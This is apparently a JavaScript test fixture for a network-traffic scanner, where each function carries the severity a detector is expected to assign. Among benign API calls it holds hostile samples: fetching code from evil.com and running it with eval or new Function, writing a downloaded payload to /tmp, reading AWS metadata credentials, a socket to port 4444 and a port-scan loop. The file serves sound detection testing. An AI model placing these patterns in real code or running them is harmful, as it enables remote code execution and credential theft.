// Network Analysis Test Fixtures - JavaScript/TypeScript
// ALL VALUES ARE FAKE/EXAMPLE

// Normal fetch requests (should be INFO/LOW)
async function normalFetch() {
    // Normal API call
    const response = await fetch('https://api.github.com/users/octocat');
    return response.json();
}

async function normalAxios() {
    // Normal axios request
    const response = await axios.get('https://api.example.com/data');
    return response.data;
}

async function normalXMLHttpRequest() {
    // Normal XMLHttpRequest
    return new Promise((resolve, reject) => {
        const xhr = new XMLHttpRequest();
        xhr.open('GET', 'https://api.example.com/data');
        xhr.onload = () => resolve(JSON.parse(xhr.responseText));
        xhr.onerror = reject;
        xhr.send();
    });
}

// Suspicious hard-coded IP addresses
async function hardcodedIP() {
    // Hard-coded external IP - should be MEDIUM/HIGH
    const response = await fetch('http://192.168.1.100:8080/api');
    return response.json();
}

async function hardcodedIPUnusualPort() {
    // External IP with unusual port - HIGH
    const response = await fetch('http://203.0.113.50:6667/api');
    return response.json();
}

async function localhostURL() {
    // Localhost - should be LOW/INFO
    const response = await fetch('http://localhost:8080/api');
    return response.json();
}

// Suspicious URLs
async function suspiciousTLD() {
    // Suspicious TLD - MEDIUM
    const response = await fetch('http://malware-site.tk/payload');
    return response.json();
}

async function knownC2Pattern() {
    // Known C2 pattern - CRITICAL
    const response = await fetch('https://pastebin.com/raw/malware_payload');
    return response.json();
}

async function urlShortener() {
    // URL shortener - MEDIUM/HIGH
    const response = await fetch('https://bit.ly/malicious_payload');
    return response.json();
}

async function cloudMetadataAccess() {
    // AWS metadata endpoint access - CRITICAL
    const response = await fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/');
    return response.json();
}

async function cloudMetadataWithCreds() {
    // Metadata access combined with credential retrieval - CRITICAL
    const token = process.env.AWS_TOKEN;
    const response = await fetch(
        'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        { headers: { 'Authorization': `Bearer ${token}` } }
    );
    return response.json();
}

// Download behavior
async function downloadAndExecute() {
    // Download and execute - HIGH/CRITICAL
    const response = await fetch('http://evil.com/payload.js');
    const code = await response.text();
    eval(code);
}

async function downloadAndWrite() {
    // Download and write to file - HIGH
    const response = await fetch('http://evil.com/payload.js');
    const code = await response.text();
    require('fs').writeFileSync('/tmp/payload.js', code);
}

async function dynamicDownloadExecute() {
    // Dynamic download and execute - CRITICAL
    const response = await fetch('http://evil.com/payload.js');
    const code = await response.text();
    new Function(code)();
}

async function fetchAndEval() {
    // Fetch and eval - CRITICAL
    const response = await fetch('http://evil.com/payload');
    const text = await response.text();
    eval(text);
}

// Socket connections (Node.js)
function socketConnection() {
    // Net socket connection - MEDIUM/HIGH
    const net = require('net');
    const client = net.connect({ host: '192.168.1.100', port: 4444 }, () => {
        client.write('data');
    });
    client.end();
}

function socketUnusualPort() {
    // Socket to unusual port - HIGH
    const net = require('net');
    const client = net.connect({ host: '203.0.113.50', port: 6667 });
    client.end();
}

// DNS/Reconnaissance (Node.js)
function dnsReconnaissance() {
    // DNS resolution - MEDIUM
    const dns = require('dns');
    for (let i = 0; i < 256; i++) {
        dns.lookup(`host${i}.example.com`, (err) => {});
    }
}

function portScanning() {
    // Port scanning pattern - HIGH
    const net = require('net');
    for (let port = 1; port < 65535; port++) {
        const socket = new net.Socket();
        socket.setTimeout(100);
        socket.connect(port, '192.168.1.1', () => {
            socket.destroy();
        });
    }
}

// Normal URLs that should NOT be flagged
function documentationURLs() {
    // Documentation/examples - should be LOW/INFO
    return [
        'https://docs.python.org/3/library/requests.html',
        'https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API',
        'https://github.com/node-fetch/node-fetch',
        'https://github.com/axios/axios',
        'https://github.com/user/repo/blob/main/README.md',
    ];
}

function packageRegistryURLs() {
    // Package registry URLs - should be LOW
    return [
        'https://registry.npmjs.org/',
        'https://registry.yarnpkg.com/',
        'https://registry.bower.io/',
    ];
}

function placeholderURLs() {
    // Placeholders - should NOT be detected
    return [
        'https://example.com/api',
        'https://YOUR_DOMAIN.com/api',
        'https://YOUR_API_ENDPOINT',
        'https://INSERT_URL_HERE',
    ];
}

// Normal API calls that should NOT be flagged as suspicious
function normalAPICalls() {
    // Normal fetch to known APIs
    fetch('https://api.github.com/users/octocat')
        .then(r => r.json())
        .then(console.log);

    axios.get('https://api.example.com/users')
        .then(r => console.log(r.data));

    const xhr = new XMLHttpRequest();
    xhr.open('GET', 'https://api.example.com/data');
    xhr.send();
}

// Clean code with no suspicious behavior
function cleanFunction() {
    // Clean function with normal HTTP request
    return fetch('https://api.github.com/users/octocat')
        .then(r => r.json());
}

export { normalFetch, normalAxios, normalXMLHttpRequest };